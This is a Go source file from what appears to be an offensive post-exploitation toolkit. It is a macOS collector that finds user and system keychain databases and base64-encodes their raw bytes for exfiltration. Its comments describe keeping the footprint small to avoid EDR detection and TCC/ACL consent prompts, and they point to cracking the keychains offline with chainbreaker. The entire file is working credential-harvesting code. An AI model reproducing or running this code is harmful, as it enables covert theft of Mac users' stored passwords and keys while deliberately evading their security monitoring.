//go:build darwin

package harvest

import (
	"context"
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"strings"
)

// maxKeychainBytes caps the raw keychain bytes we exfiltrate per file when Full
// is set. A login.keychain-db is typically tens of KB to a few MB; anything
// larger is reported by path only (fetch with `download`).
const maxKeychainBytes = 25 * 1024 * 1024

// collectKeychain locates the macOS keychain databases (mac-2). Mirroring the
// browser collector's philosophy, it deliberately does NOT decrypt on-host:
// `security dump-keychain -d` / SecKeychain* APIs decrypt via the Security
// framework, which is EDR-visible AND — unless the item ACL already lists the
// calling binary — pops a per-item GUI consent prompt (loud + user-visible).
// Instead it reports the encrypted keychain files and, when Full is set,
// attaches their raw bytes (base64) for OFFLINE decryption with the user's
// login/keychain password (e.g. chainbreaker). This keeps the host-side
// footprint to plain file reads of the user's OWN files — which need neither
// root nor Full Disk Access (the login keychain lives in the user's home).
//
// Rest-gap (honesty contract): the on-host `security dump-keychain` path is a
// deliberate NON-goal here precisely because it is loud/TCC-and-ACL-gated; run
// `tcc` (mac-5) before any such attempt. iCloud Keychain and Secure Enclave
// material never touch these files and are out of scope.
func collectKeychain(ctx context.Context, opt Options) ([]Finding, error) {
	home := homeDir()
	var out []Finding

	// User keychains live under ~/Library/Keychains. login.keychain-db is the
	// primary target; there may be additional *.keychain-db files.
	if home != "" {
		userKC := filepath.Join(home, "Library", "Keychains")
		if entries, err := os.ReadDir(userKC); err == nil {
			for _, e := range entries {
				if err := ctx.Err(); err != nil {
					return out, err
				}
				if e.IsDir() || !strings.HasSuffix(e.Name(), ".keychain-db") {
					continue
				}
				out = append(out, keychainFinding("macos_login_keychain",
					filepath.Join(userKC, e.Name()),
					"user keychain — decrypt offline with the login/keychain password", opt))
			}
		}
	}

	// System keychain (root-owned, but frequently world-readable 0644). Holds
	// system-wide secrets / 802.1X / some certs+keys. Read attempt is quiet; a
	// permission error just means it is skipped.
	if fileExists("/Library/Keychains/System.keychain") {
		out = append(out, keychainFinding("macos_system_keychain",
			"/Library/Keychains/System.keychain",
			"system keychain — decrypt offline (needs the system keychain key /var/db/SystemKey, root-only)", opt))
	}

	return out, nil
}

// keychainFinding builds an encrypted-keychain finding, attaching raw bytes only
// when Full is set and the file is within the size cap and actually readable.
func keychainFinding(typ, path, detail string, opt Options) Finding {
	fi, statErr := os.Stat(path)
	size := int64(0)
	if fi != nil {
		size = fi.Size()
	}
	f := Finding{
		Collector: CollectorKeychain,
		Type:      typ,
		Path:      path,
		Encrypted: true,
		Preview:   fmt.Sprintf("encrypted keychain, %d bytes", size),
		Detail:    detail,
	}
	if statErr != nil {
		f.Detail = detail + " (stat failed: " + statErr.Error() + ")"
		return f
	}
	if opt.Full {
		if size > maxKeychainBytes {
			f.Detail = detail + fmt.Sprintf(" (too large to exfil: %d bytes; fetch via download)", size)
		} else if data, err := os.ReadFile(path); err == nil {
			f.Value = "base64:" + base64.StdEncoding.EncodeToString(data)
		} else {
			// A permission error here is expected for System.keychain when not
			// root — report honestly rather than silently dropping the finding.
			f.Detail = detail + " (unreadable: " + err.Error() + ")"
		}
	}
	return f
}
